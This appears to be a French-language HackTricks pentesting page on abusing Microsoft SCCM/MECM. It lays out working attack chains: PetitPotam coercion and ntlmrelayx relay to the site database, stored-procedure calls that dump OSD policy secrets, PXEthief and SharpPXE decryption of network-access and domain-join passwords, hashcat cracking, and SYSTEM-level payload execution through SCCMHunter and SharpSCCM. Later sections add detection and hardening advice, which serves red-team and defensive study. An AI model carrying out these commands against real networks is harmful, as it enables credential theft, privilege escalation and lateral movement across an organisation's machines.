# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Abus de SCCM / MECM : secrets des stratégies et exécution côté client

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>En bref
En contraignant un **point de gestion (MP) de System Center Configuration Manager (SCCM)** à s’authentifier via SMB/RPC, puis en **relayant** ce compte machine NTLM vers la **base de données du site (MSSQL)** , vous obtenez les droits `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Ces rôles vous permettent d’appeler un ensemble de procédures stockées qui exposent des blobs de stratégie de **déploiement de systèmes d’exploitation (OSD)** (identifiants du compte d’accès réseau, variables de séquence de tâches, etc.).  Les blobs sont encodés en hexadécimal/chiffrés, mais peuvent être décodés et déchiffrés avec **PXEthief**, ce qui permet d’obtenir les secrets en clair.<sup>[[2]](#references)</sup>

Chaîne d’attaque à haut niveau :
1. Découvrir le MP et la base de données du site ↦ point de terminaison HTTP sans authentification `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Démarrer `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Contraindre le MP à l’aide de **PetitPotam**, PrinterBug, DFSCoerce, etc.
4. Via le proxy SOCKS, se connecter avec `mssqlclient.py -windows-auth` en utilisant le compte **<DOMAIN>\\<MP-host>$** relayé.
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (ou `MP_GetPolicyBodyAfterAuthorization`)
6. Supprimer le BOM `0xFFFE`, puis `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Des secrets tels que `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password`, etc. sont récupérés sans toucher au PXE ni aux clients.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Énumération des points de terminaison MP sans authentification
L’extension ISAPI du MP, **GetAuth.dll** , expose plusieurs paramètres qui ne nécessitent pas d’authentification (sauf si le site est en mode PKI uniquement) :<sup>[[1]](#references)</sup>

| Paramètre | Objectif |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Renvoie la clé publique du certificat de signature du site et les GUID des appareils **All Unknown Computers** *x86* / *x64* . |
| `MPLIST` | Répertorie tous les points de gestion du site. |
| `SITESIGNCERT` | Renvoie le certificat de signature du site principal (permet d’identifier le serveur du site sans LDAP). |

Récupérer les GUID qui serviront de **clientID** pour les requêtes ultérieures à la base de données :
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Relayer le compte machine du MP vers MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Lorsque la coercition se déclenche, vous devriez voir quelque chose comme :
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identifier les stratégies OSD via les procédures stockées
Se connecter via le proxy SOCKS (port 1080 par défaut) :<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Basculer vers la base de données **CM_<SiteCode>** (utiliser le code de site à 3 chiffres, par ex. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Rechercher les GUID des ordinateurs inconnus (facultatif)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Lister les stratégies attribuées
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Chaque ligne contient `PolicyAssignmentID`, `Body` (hexadécimal), `PolicyID`, `PolicyVersion`.

Concentrez-vous sur les stratégies suivantes :
* **NAAConfig** – Identifiants du compte d’accès réseau
* **TS_Sequence** – Variables de séquence de tâches (OSDJoinAccount/Password)
* **CollectionSettings** – Peut contenir des comptes d’exécution

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Récupérer le corps complet
Si vous avez déjà `PolicyID` et `PolicyVersion`, vous pouvez contourner l’exigence de clientID à l’aide de :
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> IMPORTANT : dans SSMS, augmentez la valeur « Nombre maximal de caractères récupérés » (>65535), sinon le blob sera tronqué.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Décoder et déchiffrer le blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Exemple de secrets récupérés :
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Rôles et procédures SQL pertinents
Après le relais, la connexion est associée à :<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Ces rôles exposent des dizaines d’autorisations EXEC. Les principales utilisées dans cette attaque sont :

| Procédure stockée | Objectif |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Lister les stratégies appliquées à un `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Renvoyer le corps complet de la stratégie. |
| `MP_GetListOfMPsInSiteOSD` | Renvoyé par le chemin `MPKEYINFORMATIONMEDIA`. |

Vous pouvez examiner la liste complète avec :
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Collecte des supports de démarrage PXE (SharpPXE)
* **Réponse PXE sur UDP/4011** : envoyer une demande de démarrage PXE à un point de distribution configuré pour PXE. La réponse proxyDHCP révèle des chemins de démarrage tels que `SMSBoot\\x64\\pxe\\variables.dat` (configuration chiffrée) et `SMSBoot\\x64\\pxe\\boot.bcd`, ainsi qu’un éventuel bloc de clé chiffré.<sup>[[4]](#references)</sup>
* **Récupérer les artefacts de démarrage via TFTP** : utiliser les chemins renvoyés pour télécharger `variables.dat` via TFTP (sans authentification). Le fichier est de petite taille (quelques Ko) et contient les variables de média chiffrées.
* **Déchiffrer ou casser** :
  - Si la réponse inclut la clé de déchiffrement, la fournir à **SharpPXE** pour déchiffrer directement `variables.dat`.
  - Si aucune clé n’est fournie (média PXE protégé par un mot de passe personnalisé), SharpPXE génère un hachage **compatible avec Hashcat** `$sccm$aes128$...` pour une attaque hors ligne. Une fois le mot de passe récupéré, déchiffrer le fichier.
* **Analyser le XML déchiffré** : les variables en clair contiennent des métadonnées de déploiement SCCM (**URL du point de gestion**, **code de site**, GUID de média et autres identifiants). SharpPXE les analyse et affiche une commande **SharpSCCM** prête à l’emploi, avec les paramètres GUID/PFX/site préremplis pour les abus ultérieurs.
* **Prérequis** : seule une connectivité réseau vers l’écouteur PXE (UDP/4011) et TFTP est nécessaire ; aucun privilège d’administrateur local n’est requis.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Exécution du client SCCM pour le déplacement latéral

Il s’agit d’un **abus de l’autorité de déploiement légitime**, et non d’une vulnérabilité SCCM exploitable sans authentification : l’opérateur doit déjà détenir un rôle permettant de déployer des applications ou de créer/approuver des scripts client (ou contrôler un composant/compte disposant de ces droits). L’exécution qui en résulte peut s’effectuer en tant qu’utilisateur connecté ou en tant que `SYSTEM`, ce qui fait d’un plan de contrôle SCCM compromis un puissant vecteur de déplacement latéral.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Scripts client avec SCCMHunter

Après s’être connecté au serveur de site avec [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), résoudre la cible en son ID de ressource SCCM, passer dans son contexte et soumettre un script PowerShell. L’outil peut créer, approuver et exécuter le script SCCM temporaire, en récupérer le résultat, puis le supprimer ; sur les sites qui interdisent à un auteur d’approuver son propre script, des identifiants d’approbation distincts sont nécessaires.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

La filiation habituelle côté client est `CcmExec.exe -> PowerShell.exe`. Si le script écrit via `$env:USERPROFILE` et que le résultat se retrouve sous `C:\Windows\System32\config\systemprofile`, le contexte d’exécution sélectionné était `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Déploiement d’applications avec SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) peut créer une application/un déploiement temporaire pour un appareil et exécuter une commande, un chemin local ou un chemin UNC. `-s` sélectionne le contexte `SYSTEM` ; sans cette option, `exec` utilise par défaut l’utilisateur connecté. Le chemin doit déjà être accessible depuis la cible/le contexte sélectionné.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

L’exécution d’applications a une filiation différente de celle de la fonctionnalité de script client. `CcmExec.exe` reçoit la stratégie et utilise `CITaskMgr.dll` pour soumettre une requête WMI locale asynchrone ; le processus `WmiPrvSE.exe` déjà en cours d’exécution, qui héberge le fournisseur SCCM, crée le processus. Par conséquent, un détecteur limité à `CcmExec.exe -> PowerShell.exe` ne repère pas l’exécution par déploiement d’application.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

La requête contient `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` et `SessionId`. `AppProvider.dll` lit ces données, résout le synclet de déploiement et atteint `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser` ; le wrapper SCCM dans `ccmcore.dll` crée ensuite le processus. Cela explique pourquoi `WmiPrvSE.exe`, et non `CcmExec.exe`, est enregistré comme processus parent de la charge utile.<sup>[[7]](#references)</sup>

> **Conseil de rétro-ingénierie :** dans un appel COM 64 bits décompilé sous la forme `(**(code **)(*services + 0xc8))(services, ...)`, diviser le décalage en octets par la taille du pointeur : `0xc8 / 8 = 25`. La correspondance du slot 25 dans `IWbemServices` identifie `ExecMethodAsync`, qui retourne immédiatement tandis que WMI transmet la requête au fournisseur.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Détection des applications et exécution des packages

Corrélez les **chargements de modules à la création de processus**, plutôt que de vous fier uniquement aux noms des processus parents. Lorsque la télémétrie Sysmon Image Load est activée, repérez les instances de `WmiPrvSE.exe` qui chargent `C:\Windows\CCM\AppProvider.dll`, puis reliez le `ProcessGuid` de ce processus aux événements ultérieurs de création de processus dont le `ParentProcessGuid` correspond. Regroupez l’image enfant et la ligne de commande sur l’ensemble des terminaux : une charge utile observée sur quelques clients seulement mérite d’être priorisée par rapport à un lanceur de déploiement courant. La rareté est une heuristique, pas une preuve : il existe des déploiements ponctuels légitimes et un adversaire peut déployer à grande échelle.<sup>[[7]](#references)</sup>

Tenez compte de ces angles morts lors de l’établissement de la référence :<sup>[[7]](#references)</sup>

- Une application x86 peut produire `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` plutôt qu’un processus enfant direct de l’application.
- Un déploiement de **package** peut entièrement contourner `WmiPrvSE.exe` : `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Un déploiement d’application peut lancer intentionnellement PowerShell, produisant ainsi `WmiPrvSE.exe -> PowerShell.exe` ; la journalisation des blocs de script PowerShell (ID d’événement `4104`) reste utile pour récupérer le contenu des scripts.

Sur les clients, collectez `C:\Windows\CCM\Logs\AppEnforce.log` pour obtenir les détails de l’application des installations/désinstallations d’applications. `execmgr.log` consigne plutôt les packages et les séquences de tâches ; ingérez donc les deux journaux lors de la recherche dans les chemins de déploiement d’applications et de packages.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Détection et renforcement de la sécurité
1. **Surveillez les connexions aux MP** – toute connexion d’un compte d’ordinateur MP depuis une adresse IP qui n’est pas celle de son hôte ≈ relais.<sup>[[1]](#references)</sup>
2. Activez **Extended Protection for Authentication (EPA)** sur la base de données du site (`PREVENT-14`).
3. Désactivez NTLM lorsqu’il est inutilisé, imposez la signature SMB et restreignez RPC (
   mêmes mesures d’atténuation que pour `PetitPotam`/`PrinterBug`).
4. Renforcez les communications entre MP et base de données avec IPSec / TLS mutuel.
5. **Limitez l’exposition PXE** – filtrez UDP/4011 et TFTP pour les VLAN de confiance, exigez des mots de passe PXE et déclenchez une alerte en cas de téléchargement TFTP de `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Voir aussi
* Principes fondamentaux du relais NTLM :
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Abus de MSSQL et post-exploitation :
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références
- [1] [Je voudrais parler à votre responsable : voler des secrets grâce aux relais de points de gestion](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 et ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Démasquer l’exécution des applications SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Méthode IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Référence du fichier journal - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
